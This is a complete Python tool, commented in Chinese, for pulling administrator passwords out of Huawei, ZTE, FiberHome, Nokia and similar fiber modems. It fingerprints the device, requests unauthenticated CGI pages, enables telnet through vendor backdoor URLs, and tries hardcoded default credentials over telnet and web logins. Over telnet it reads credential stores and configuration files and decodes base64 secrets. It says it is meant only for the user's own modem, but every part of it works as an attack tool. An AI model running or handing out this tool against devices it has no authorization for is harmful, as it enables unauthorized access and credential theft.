#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
光猫超级密码合集提取脚本
========================
仅用于你自己的光猫：找回 telnet 密码和超级管理员密码。
纯 Python 标准库，不用装任何依赖；Windows / macOS / Linux / 飞牛 NAS 都能跑。

用法：
    python3 ont_unlock.py                  # 交互式，默认探测 192.168.1.1
    python3 ont_unlock.py 192.168.1.1
    python3 ont_unlock.py 192.168.1.1 -u user -p "光猫标签上的密码"
    python3 ont_unlock.py 192.168.1.1 --brand zte
    python3 ont_unlock.py 192.168.1.1 --probe-only     # 只识别型号，不尝试提取

流程：先认型号（读光猫首页标题 / Server 头 / 跳转地址 / telnet 横幅 / MAC 前缀），
再按型号走对应路子。所有路子都只读不写，不改光猫任何配置——
唯一例外是“开 telnet”那一步（只会把 telnet 功能打开，不改密码、不改配置）。

各型号路子（公开的常规方法）：
  华为    ：读 /cgi-bin/baseinfoset.cgi（超密以 ASCII 码形式藏在里面）；
            telnet root/admin 进 shell，grep hw_ctree.xml 找 telecomadmin；
            试默认超密 telecomadmin / nE7jA%5m。
  中兴    ：telnet root/Zte521，sendcmd 1 DB p UserInfo / DevAuthInfo 直接读出超密；
            若 telnet 没开，先用标签账号走 telnet.gch 开 telnet。
  烽火    ：读 /cgi-bin/baseinfoset.cgi；telnet admin/admin，get telname / get telpwd；
            或 telnetenable.cgi?key=<MAC> 开 telnet，密码是 Fh@<MAC后6位>；
            shell 里读 /fhconf/backpresettings.conf 的 AdminPassword（base64）。
  九联等 .gch 系：telnet.gch 开 telnet 后走中兴路子。
  诺基亚  ：telnet ONTUSER/SUGAR2A041（实验性，未验证）。

注意：
  * 必须在家庭局域网里跑（电脑连家里网，或在 NAS 上跑）。
  * 光猫是桥接模式时，管理地址可能和路由器冲突，连不上就把电脑网线
    直接插光猫 LAN 口再跑，IP 用 192.168.1.1。
  * 新固件可能关了 telnet、或把超密改成了每台随机的，脚本读的是设备
    当下的真实密码，猜不到就只能走 baseinfoset.cgi / 配置文件那条路。
"""

import argparse
import base64
import getpass
import http.client
import re
import socket
import subprocess
import sys
import time
import urllib.parse

VERSION = "1.0.0"


def log(msg, level="info"):
    mark = {"info": "[*]", "ok": "[OK]", "fail": "[--]", "warn": "[!!]"}[level]
    print("%s %s" % (mark, msg), flush=True)


# ---------------------------------------------------------------- HTTP 工具
def http_get(ip, port, path, timeout=6, headers=None):
    """返回 (status, headers_dict, body_bytes)，失败返回 (None, {}, b"")。"""
    try:
        conn = http.client.HTTPConnection(ip, port, timeout=timeout)
        conn.request("GET", path, headers=headers or {"User-Agent": "Mozilla/5.0"})
        resp = conn.getresponse()
        body = resp.read()
        hdrs = {k.lower(): v for k, v in resp.getheaders()}
        conn.close()
        return resp.status, hdrs, body
    except Exception:
        return None, {}, b""


def tcp_open(ip, port, timeout=3):
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        s.close()
        return True
    except Exception:
        return False


def get_mac(ip):
    """尽力从本机 ARP 表里拿光猫 MAC（烽火 telnetenable 需要）。拿不到返回 None。"""
    # Linux：读 /proc/net/arp
    try:
        with open("/proc/net/arp") as f:
            for line in f.readlines()[1:]:
                parts = line.split()
                if len(parts) >= 4 and parts[0] == ip:
                    mac = parts[3].strip().upper()
                    if re.match(r"^([0-9A-F]{2}:){5}[0-9A-F]{2}$", mac):
                        return mac
    except Exception:
        pass
    # Windows / macOS：arp -a
    try:
        out = subprocess.run(["arp", "-a", ip], capture_output=True,
                             text=True, timeout=8).stdout
        m = re.search(r"([0-9a-fA-F]{2}[:-]){5}[0-9a-fA-F]{2}", out)
        if m:
            return m.group(0).replace("-", ":").upper()
    except Exception:
        pass
    return None


# ---------------------------------------------------------------- ASCII 码解码
def decode_ascii_runs(text):
    """把 '116&101&108...' 这样的 ASCII 码串解成明文，返回解出的字符串列表。"""
    out = []
    for m in re.finditer(r"(?:\d{2,3}&){3,}\d{2,3}", text):
        try:
            s = "".join(chr(int(x)) for x in m.group(0).split("&"))
        except ValueError:
            continue
        if s and all(32 <= ord(c) <= 126 for c in s):
            out.append(s)
    return out


def find_super_passwords(text):
    """从一段文本（baseinfoset.cgi 返回内容）里找超级密码候选。返回 [(账号, 密码)]。"""
    cands = []
    # 1) 先解 ASCII 码串，再在解出的明文里找
    for s in decode_ascii_runs(text):
        for m in re.finditer(r"(telecomadmin|CUAdmin|admin)[0-9A-Za-z]{0,16}", s):
            word = m.group(0)
            if word not in (c[1] for c in cands):
                cands.append(("telecomadmin" if "telecomadmin" in word else
                              "CUAdmin" if "CUAdmin" in word else "admin", word))
    # 2) 明文里直接找
    for m in re.finditer(r"(telecomadmin|CUAdmin)\s*[:=]?\s*([0-9A-Za-z@#%!]{6,32})", text):
        cands.append((m.group(1), m.group(2)))
    # 3) Password= 字段
    for m in re.finditer(r"[Pp]assword\s*[:=]\s*\"?([0-9A-Za-z@#%!]{6,32})\"?", text):
        if not any(m.group(1) == c[1] for c in cands):
            cands.append(("", m.group(1)))
    return cands


# ---------------------------------------------------------------- 配置解析
def parse_hw_ctree(text):
    """从华为 hw_ctree.xml 文本里找 UserName/Password。返回 [(账号, 密码)]。"""
    found = []
    for m in re.finditer(
            r'UserName\s*=\s*"([^"]+)"[^>]{0,400}?Password\s*=\s*"([^"]+)"', text):
        found.append((m.group(1), m.group(2)))
    return found


def parse_zte_db(text):
    """解析中兴 sendcmd 输出，按“行号块”分组，返回 [ {键: 值}, ... ]。

    sendcmd 的输出是这样的结构，同一张表里多行，每行有自己的账号密码，
    不能合成一个 dict（后一行会覆盖前一行，导致账号密码配错行）：
        UserInfo:
          0:
            Username=telecomadmin
            Password=zte987654
          1:
            Username=user
            Password=user1234
    """
    rows = []
    cur = None
    for line in text.splitlines():
        if re.match(r"\s*\d+\s*:\s*$", line):
            cur = {}
            rows.append(cur)
            continue
        m = re.match(r"\s*([A-Za-z_][\w]*)\s*=\s*(\S+)", line)
        if m:
            if cur is None:
                cur = {}
                rows.append(cur)
            cur[m.group(1)] = m.group(2)
    return rows


def parse_fh_backpresettings(text):
    """解析烽火 backpresettings.conf 里的 AdminPassword（base64）。返回明文或 None。"""
    m = re.search(r"<AdminPassword>([^<]+)</AdminPassword>", text)
    if not m:
        return None
    try:
        return base64.b64decode(m.group(1)).decode("utf-8", "ignore")
    except Exception:
        return None


# ---------------------------------------------------------------- Telnet 客户端（纯 socket，不依赖 telnetlib）
class TelnetClient:
    def __init__(self, host, port=23, timeout=8):
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.settimeout(timeout)
        self.buf = b""

    def _handle_iac(self, data):
        out = bytearray()
        i = 0
        while i < len(data):
            b = data[i]
            if b == 255 and i + 1 < len(data):
                cmd = data[i + 1]
                if cmd in (251, 252, 253, 254) and i + 2 < len(data):
                    opt = data[i + 2]
                    if cmd == 253:      # 对方 DO -> 我方 WONT
                        self.sock.sendall(bytes([255, 252, opt]))
                    elif cmd == 251:    # 对方 WILL -> 我方 DONT
                        self.sock.sendall(bytes([255, 254, opt]))
                    i += 3
                    continue
                if cmd == 250:          # SB ... SE，直接跳过
                    j = data.find(bytes([255, 240]), i + 2)
                    i = len(data) if j == -1 else j + 2
                    continue
                i += 2
                continue
            out.append(b)
            i += 1
        return bytes(out)

    def read_until(self, patterns, timeout=8):
        """等到任一 pattern 出现，返回 (下标, 已读文本)；超时返回 (-1, 已读文本)。"""
        self.sock.settimeout(timeout)
        deadline = time.time() + timeout
        while time.time() < deadline:
            for idx, p in enumerate(patterns):
                pos = self.buf.find(p)
                if pos != -1:
                    out = self.buf[:pos + len(p)]
                    self.buf = self.buf[pos + len(p):]
                    return idx, out.decode("utf-8", "ignore")
            try:
                chunk = self.sock.recv(4096)
            except socket.timeout:
                break
            except OSError:
                break
            if not chunk:
                break
            self.buf += self._handle_iac(chunk)
        text = self.buf.decode("utf-8", "ignore")
        self.buf = b""
        return -1, text

    def drain(self, timeout=2.0):
        """读光当前可读的所有输出。"""
        self.sock.settimeout(0.5)
        data = b""
        end = time.time() + timeout
        while time.time() < end:
            try:
                chunk = self.sock.recv(4096)
            except socket.timeout:
                break
            except OSError:
                break
            if not chunk:
                break
            data += self._handle_iac(chunk)
        return data.decode("utf-8", "ignore")

    def send(self, s):
        self.sock.sendall(s.encode() + b"\r\n")

    def close(self):
        try:
            self.sock.close()
        except Exception:
            pass


def telnet_login(ip, user, password, port=23, timeout=8):
    """telnet 登录，成功返回 TelnetClient，失败返回 None。"""
    try:
        tn = TelnetClient(ip, port, timeout)
    except Exception:
        return None
    idx, _ = tn.read_until([b"login:", b"Login:", b"username:", b"Username:",
                            b"User:", b"Password:", b"password:"], timeout)
    if idx == -1:
        tn.close()
        return None
    if idx <= 4:  # 先问用户名
        tn.send(user)
        idx2, _ = tn.read_until([b"Password:", b"password:"], timeout)
        if idx2 == -1:
            tn.close()
            return None
    tn.send(password)
    idx3, out = tn.read_until([b"#", b"$", b">", b"Login incorrect",
                               b"incorrect", b"failed", b"Login failed"], timeout)
    if idx3 == -1:
        tn.close()
        return None
    low = out.lower()
    if "incorrect" in low or "failed" in low or "login:" in low:
        tn.close()
        return None
    return tn


def telnet_run(tn, commands, settle=1.0):
    """依次执行命令，返回全部输出文本。"""
    out_all = ""
    for cmd in commands:
        tn.send(cmd)
        time.sleep(settle)
        out_all += tn.drain(2.0) + "\n"
    return out_all


# ---------------------------------------------------------------- 各型号方法
def method_baseinfoset(ip, http_port):
    """华为/烽火通用：读 /cgi-bin/baseinfoset.cgi，超密以 ASCII 码藏在里面。"""
    for path in ("/cgi-bin/baseinfoset.cgi", "/baseinfoset.cgi"):
        st, _, body = http_get(ip, http_port, path)
        if st != 200 or not body:
            continue
        text = body.decode("utf-8", "ignore")
        cands = find_super_passwords(text)
        if cands:
            return cands, text
    return [], ""


def method_huawei_telnet(ip, telnet_port):
    """华为：telnet 进 shell，grep hw_ctree.xml。"""
    creds = [("root", "admin"), ("root", "root"),
             ("telecomadmin", "nE7jA%5m"), ("admin", "admin")]
    for user, pwd in creds:
        tn = telnet_login(ip, user, pwd, telnet_port)
        if not tn:
            log("telnet %s/%s 登录失败" % (user, pwd), "fail")
            continue
        log("telnet %s/%s 登录成功" % (user, pwd), "ok")
        out = telnet_run(tn, ["shell",
                              "grep telecomadmin /mnt/jffs2/hw_ctree.xml",
                              "grep -i password /mnt/jffs2/hw_ctree.xml | head -20"])
        tn.close()
        found = parse_hw_ctree(out)
        if found:
            return found, out
        # 把含 telecomadmin 的原始行也留给用户看
        lines = [l for l in out.splitlines() if "telecomadmin" in l.lower()]
        if lines:
            return [("telecomadmin", "(见原始行，密码可能是加密形态)")] + \
                   [("", l.strip()[:200]) for l in lines], out
    return [], ""


def method_zte_telnet(ip, telnet_port):
    """中兴：telnet 后 sendcmd 读配置库，超密是明文。"""
    creds = [("root", "Zte521"), ("root", "root"), ("admin", "admin"),
             ("telecomadmin", "telecomadmin"),
             ("CMCCAdmin", "aDm8H%MdA")]
    for user, pwd in creds:
        tn = telnet_login(ip, user, pwd, telnet_port)
        if not tn:
            log("telnet %s/%s 登录失败" % (user, pwd), "fail")
            continue
        log("telnet %s/%s 登录成功" % (user, pwd), "ok")
        out = telnet_run(tn, ["sendcmd 1 DB p UserInfo",
                              "sendcmd 1 DB p DevAuthInfo",
                              "sendcmd 1 DB p DevAuthServ"])
        tn.close()
        rows = parse_zte_db(out)
        found = []
        for row in rows:
            user = row.get("Username") or row.get("User") or \
                row.get("SuperUser") or row.get("SuperUserName")
            pw = row.get("Password") or row.get("Pass") or \
                row.get("SuperUserPassword") or row.get("SuperPass")
            if user and pw:
                found.append((user, pw))
            elif row.get("SuperUserPassword"):
                found.append(("superuser", row["SuperUserPassword"]))
        if found:
            return found, out
        if rows:
            log("读到了配置表但没解析出超密，原始行如下：%s" % rows, "warn")
            return [("", str(rows))], out
    return [], ""


def method_zte_telnet_enable(ip, http_port, user, pwd):
    """中兴/九联 .gch 系：用标签账号调 telnet.gch 打开 telnet。"""
    if not user or not pwd:
        return False
    path = "/usr=%s&psw=%s&cmd=1&telnet.gch" % (
        urllib.parse.quote(user), urllib.parse.quote(pwd))
    for port in (http_port, 80, 8080):
        st, _, body = http_get(ip, port, path)
        if b"TelnetSet Success" in body:
            log("telnet.gch 已打开 telnet（端口 %d）" % port, "ok")
            return True
    log("telnet.gch 没能打开 telnet（可能不是 .gch 系固件）", "fail")
    return False


def method_fiberhome_telnet(ip, telnet_port, mac):
    """烽火：telnet 后 get telname / get telpwd；或进 shell 读配置文件。"""
    mac6 = ""
    if mac:
        mac6 = mac.replace(":", "").replace("-", "")[-6:].upper()
    creds = [("admin", "admin"), ("root", "root")]
    if mac6:
        creds.append(("admin", "Fh@" + mac6))
    for user, pwd in creds:
        tn = telnet_login(ip, user, pwd, telnet_port)
        if not tn:
            log("telnet %s/%s 登录失败" % (user, pwd), "fail")
            continue
        log("telnet %s/%s 登录成功" % (user, pwd), "ok")
        out = telnet_run(tn, ["get telname", "get telpwd", "sh",
                              "cat /fhconf/backpresettings.conf",
                              "cat /config/config.xml"])
        tn.close()
        found = []
        m = re.search(r"(CUAdmin[0-9A-Za-z]{6,16})", out)
        if m:
            found.append(("CUAdmin", m.group(1)))
        admin_pw = parse_fh_backpresettings(out)
        if admin_pw:
            found.append(("admin(配置文件)", admin_pw))
        if found:
            return found, out
        if "telname" in out.lower() or "CUAdmin" in out:
            log("telnet 通了但没读出超密，原始输出已记录", "warn")
            return [("", out[:1500])], out
    return [], ""


def method_fh_telnetenable(ip, http_port, mac):
    """烽火：telnetenable.cgi?key=<MAC> 开 telnet，密码 Fh@<MAC后6位>。"""
    if not mac:
        return False
    key = mac.replace(":", "").replace("-", "").upper()
    for port in (http_port, 80, 8080):
        st, _, body = http_get(ip, port, "/telnetenable.cgi?key=" + key)
        if st == 200:
            log("telnetenable.cgi 已请求（端口 %d）" % port, "ok")
            return True
    return False


def method_nokia_telnet(ip, telnet_port):
    """诺基亚：telnet ONTUSER/SUGAR2A041（实验性，未验证）。"""
    tn = telnet_login(ip, "ONTUSER", "SUGAR2A041", telnet_port)
    if not tn:
        log("telnet ONTUSER/SUGAR2A041 登录失败", "fail")
        return [], ""
    log("telnet ONTUSER 登录成功", "ok")
    out = telnet_run(tn, ["help", "cfgcli -p", "print"])
    tn.close()
    return [("", out[:1500])], out


def method_config_download(ip, http_port):
    """通用：尝试下载配置文件，保存到当前目录，顺手 grep 密码字段。"""
    paths = ["/hw_ctree.xml", "/config.xml", "/ctce8_HG220GS.cfg",
             "/backupsettings.conf", "/fhconf/backpresettings.conf"]
    got = []
    for p in paths:
        st, _, body = http_get(ip, http_port, p)
        if st == 200 and len(body) > 100:
            name = "ont_config_%s" % p.rsplit("/", 1)[-1]
            with open(name, "wb") as f:
                f.write(body)
            log("下载了配置文件：%s（%d 字节）" % (name, len(body)), "ok")
            text = body.decode("utf-8", "ignore")
            found = parse_hw_ctree(text)
            admin_pw = parse_fh_backpresettings(text)
            if admin_pw:
                found.append(("admin(配置文件)", admin_pw))
            for u, pw in found:
                got.append((u, pw))
            for line in text.splitlines():
                if re.search(r"password|Password", line) and len(line) < 300:
                    got.append(("", line.strip()[:200]))
    return got


def method_web_defaults(ip, http_port):
    """通用：试几个常见默认超密能不能登上 web（只判断，不改东西）。"""
    pairs = [("telecomadmin", "nE7jA%5m"), ("telecomadmin", "admintelecom"),
             ("admin", "admin"), ("user", "user"), ("CUAdmin", "CUAdmin")]
    hits = []
    for user, pwd in pairs:
        for path in ("/login.cgi", "/goform/login", "/cgi-bin/login.cgi"):
            try:
                conn = http.client.HTTPConnection(ip, http_port, timeout=5)
                body = urllib.parse.urlencode(
                    {"Username": user, "Password": pwd,
                     "username": user, "password": pwd})
                conn.request("POST", path, body,
                             {"Content-Type": "application/x-www-form-urlencoded"})
                resp = conn.getresponse()
                data = resp.read()
                conn.close()
                if resp.status in (200, 302) and \
                        (b"success" in data.lower() or b"index" in data.lower()
                         or resp.status == 302):
                    hits.append((user, pwd))
                    log("web 默认口令可能有效：%s / %s" % (user, pwd), "ok")
                    break
            except Exception:
                pass
    return hits


# ---------------------------------------------------------------- 识别型号
def fingerprint(ip, http_port, telnet_port):
    """认型号。返回 (品牌, 证据列表)。品牌：huawei / zte / fiberhome / nokia / gch / unknown"""
    score = {"huawei": 0, "zte": 0, "fiberhome": 0, "nokia": 0, "gch": 0}
    ev = []
    for port in (http_port, 80, 8080):
        st, hdrs, body = http_get(ip, port, "/")
        if st is None:
            continue
        text = body.decode("utf-8", "ignore")
        title = ""
        m = re.search(r"<title>(.*?)</title>", text, re.I | re.S)
        if m:
            title = m.group(1).strip()
        blob = (title + " " + hdrs.get("server", "") + " " +
                hdrs.get("location", "") + " " + text[:3000]).lower()
        ev.append("HTTP %d：状态 %s，标题 [%s]，Server [%s]" % (
            port, st, title, hdrs.get("server", "")))
        if "huawei" in blob or "hg8" in blob or "hw_ctree" in blob:
            score["huawei"] += 3
        if "zte" in blob or "f660" in blob or "f600" in blob or "f650" in blob:
            score["zte"] += 3
        if "fiberhome" in blob or "烽火" in blob or "hg2201" in blob or \
                "fhconf" in blob or "cuadmin" in blob:
            score["fiberhome"] += 3
        if "nokia" in blob or "alcatel" in blob or "g-140" in blob:
            score["nokia"] += 3
        if ".gch" in blob or "ung220" in blob or "cmcc" in blob:
            score["gch"] += 2
        if "telecomadmin" in blob:
            score["huawei"] += 1
    # 特征路径
    for path, tag in (("/login.gch", "gch"), ("/cu.html", "cu"),
                      ("/servmngr.html", "servmngr")):
        st, _, _ = http_get(ip, http_port, path)
        if st == 200:
            ev.append("特征路径 %s 存在" % path)
            if tag == "gch":
                score["gch"] += 2
                score["zte"] += 1
            if tag == "cu":
                score["huawei"] += 1
                score["fiberhome"] += 1
            if tag == "servmngr":
                score["fiberhome"] += 2
    # telnet 横幅
    try:
        s = socket.create_connection((ip, telnet_port), timeout=4)
        s.settimeout(4)
        banner = s.recv(1024).decode("utf-8", "ignore")
        s.close()
        if banner.strip():
            ev.append("telnet 横幅：%s" % banner.strip()[:120])
            bl = banner.lower()
            if "huawei" in bl:
                score["huawei"] += 2
            if "zte" in bl:
                score["zte"] += 2
            if "fiberhome" in bl or "fh" in bl:
                score["fiberhome"] += 1
    except Exception:
        ev.append("telnet 23 端口没开（或被挡）")
    # MAC 前缀（弱证据）
    mac = get_mac(ip)
    if mac:
        ev.append("MAC：%s" % mac)
        oui = mac.replace(":", "")[:6]
        if oui in ("00259E", "E0191D", "744A3A"):
            score["huawei"] += 1
        if oui in ("0019C6", "344B50"):
            score["zte"] += 1
    brand = max(score, key=score.get)
    if score[brand] <= 0:
        brand = "unknown"
    return brand, ev, mac


# ---------------------------------------------------------------- 主流程
def main():
    ap = argparse.ArgumentParser(description="光猫超级密码合集提取脚本（仅用于自己的光猫）")
    ap.add_argument("ip", nargs="?", default="192.168.1.1", help="光猫管理地址，默认 192.168.1.1")
    ap.add_argument("-u", "--user", default="", help="光猫标签上的普通用户名（默认 user）")
    ap.add_argument("-p", "--password", default="", help="光猫标签上的普通密码")
    ap.add_argument("--brand", default="",
                    choices=["", "huawei", "zte", "fiberhome", "nokia", "gch"],
                    help="已知型号可直接指定，跳过识别")
    ap.add_argument("--mac", default="", help="光猫 MAC（烽火 telnetenable 需要，拿不到时可手动给）")
    ap.add_argument("--http-port", type=int, default=80, help="光猫 web 端口，默认 80")
    ap.add_argument("--telnet-port", type=int, default=23, help="telnet 端口，默认 23")
    ap.add_argument("--probe-only", action="store_true", help="只识别型号，不尝试提取")
    args = ap.parse_args()

    ip = args.ip
    print("光猫超级密码合集提取 v%s（仅用于自己的光猫）" % VERSION)
    print("目标：%s（web %d / telnet %d）" % (ip, args.http_port, args.telnet_port))

    if not tcp_open(ip, args.http_port) and not tcp_open(ip, args.telnet_port):
        log("连不上 %s：web 和 telnet 都不通" % ip, "fail")
        print("可能的原因：")
        print("  1. 光猫管理地址不是 %s，看看电脑网关是多少" % ip)
        print("     Windows：cmd 里输入 ipconfig，看“默认网关”")
        print("     飞牛/NAS：输入 ip route，看 default via 后面的地址")
        print("  2. 光猫是桥接模式，管理口和路由器地址冲突：把电脑网线直接插")
        print("     光猫 LAN 口再跑，IP 一般还是 192.168.1.1")
        return 1

    brand = args.brand
    mac = args.mac.upper() or None
    if not brand:
        log("正在识别光猫型号…")
        brand, ev, mac_found = fingerprint(ip, args.http_port, args.telnet_port)
        for e in ev:
            print("    " + e)
        if mac_found and not mac:
            mac = mac_found
        names = {"huawei": "华为", "zte": "中兴", "fiberhome": "烽火",
                 "nokia": "诺基亚", "gch": ".gch 系（中兴/九联等）",
                 "unknown": "未知（走通用路子）"}
        log("识别结果：%s" % names.get(brand, brand), "ok" if brand != "unknown" else "warn")
    else:
        log("按指定型号走：%s" % brand, "info")
        if not mac:
            mac = get_mac(ip)
    if mac:
        log("光猫 MAC：%s" % mac)
    if args.probe_only:
        return 0

    # 标签账号：没给就问一句（中兴/九联开 telnet 要用）
    label_user = args.user or "user"
    label_pwd = args.password
    if not label_pwd and brand in ("zte", "gch"):
        try:
            label_pwd = getpass.getpass(
                "光猫标签上的普通密码（回车跳过，中兴开 telnet 时可能用到）：")
        except Exception:
            label_pwd = ""

    found = []  # [(账号, 密码, 来源)]

    def collect(pairs, src):
        for u, p in pairs:
            if p and (u, p) not in [(a, b) for a, b, _ in found]:
                found.append((u, p, src))
                log("拿到凭据 [%s]：%s / %s" % (src, u, p), "ok")

    if brand == "huawei":
        log("== 华为路子：baseinfoset.cgi ==")
        cands, _ = method_baseinfoset(ip, args.http_port)
        collect([(u or "telecomadmin", p) for u, p in cands], "baseinfoset.cgi")
        if not found:
            log("== 华为路子：telnet 读 hw_ctree.xml ==")
            pairs, _ = method_huawei_telnet(ip, args.telnet_port)
            collect(pairs, "telnet hw_ctree.xml")
        if not found:
            log("== 华为路子：试默认超密登 web ==")
            collect([(u, p) for u, p in
                     method_web_defaults(ip, args.http_port)], "web 默认口令")
    elif brand in ("zte", "gch"):
        if label_pwd:
            log("== 先用标签账号开 telnet（telnet.gch）==")
            method_zte_telnet_enable(ip, args.http_port, label_user, label_pwd)
        log("== 中兴路子：telnet sendcmd 读配置库 ==")
        pairs, _ = method_zte_telnet(ip, args.telnet_port)
        collect(pairs, "telnet sendcmd")
        if not found:
            log("== 中兴路子：baseinfoset.cgi ==")
            cands, _ = method_baseinfoset(ip, args.http_port)
            collect([(u or "telecomadmin", p) for u, p in cands], "baseinfoset.cgi")
    elif brand == "fiberhome":
        log("== 烽火路子：baseinfoset.cgi ==")
        cands, _ = method_baseinfoset(ip, args.http_port)
        collect([(u or "CUAdmin", p) for u, p in cands], "baseinfoset.cgi")
        if not found:
            log("== 烽火路子：telnet get telname/telpwd ==")
            pairs, _ = method_fiberhome_telnet(ip, args.telnet_port, mac)
            collect(pairs, "telnet get telpwd")
        if not found and mac:
            log("== 烽火路子：telnetenable.cgi 开 telnet 再试 ==")
            if method_fh_telnetenable(ip, args.http_port, mac):
                pairs, _ = method_fiberhome_telnet(ip, args.telnet_port, mac)
                collect(pairs, "telnet get telpwd")
    elif brand == "nokia":
        log("== 诺基亚路子（实验性）==")
        pairs, _ = method_nokia_telnet(ip, args.telnet_port)
        collect(pairs, "telnet")
    else:
        log("== 型号不明，走通用路子 ==")
        cands, _ = method_baseinfoset(ip, args.http_port)
        collect([(u or "telecomadmin", p) for u, p in cands], "baseinfoset.cgi")
        if not found:
            pairs, _ = method_zte_telnet(ip, args.telnet_port)
            collect(pairs, "telnet sendcmd（中兴路子）")
        if not found:
            pairs, _ = method_huawei_telnet(ip, args.telnet_port)
            collect(pairs, "telnet hw_ctree.xml（华为路子）")
        if not found:
            pairs, _ = method_fiberhome_telnet(ip, args.telnet_port, mac)
            collect(pairs, "telnet get telpwd（烽火路子）")

    if not found:
        log("== 通用路子：下载配置文件 ==")
        collect([(u or "(见文件内容)", p) for u, p in
                 method_config_download(ip, args.http_port)], "配置文件")
        if not found:
            collect([(u, p) for u, p in
                     method_web_defaults(ip, args.http_port)], "web 默认口令")

    print()
    print("=" * 56)
    if found:
        print("结果：拿到以下凭据（拿超级管理员那组去登录光猫 web）：")
        for u, p, src in found:
            print("  [%s] %s / %s" % (src, u, p))
        print("登录地址：http://%s/（有的型号是 http://%s:8080/ 或 /CU.html）"
              % (ip, ip))
        print("提醒：先备份配置再改东西。改桥接在“网络-宽带设置”里，")
        print("把 INTERNET 那条由 route 改成 bridge，拨号交给路由器。")
    else:
        print("这次没拿到。可能的原因和下一步：")
        print("  1. telnet 被新固件关了，且 baseinfoset.cgi 也被堵了——")
        print("     试试用标签账号登录光猫 web，看有没有 telnet 开关页面")
        print("     （烽火：/servmngr.html；华为：找找有没有 telnet 选项）。")
        print("  2. 超密被运营商改成了每台随机的——打 10010 / 装维电话，")
        print("     报宽带账号就能要到；或者把光猫型号和固件版本发我，我再找路子。")
        print("  3. 确认跑脚本的电脑和光猫在同一个局域网（见开头的提示）。")
    print("=" * 56)
    return 0 if found else 2


if __name__ == "__main__":
    sys.exit(main())
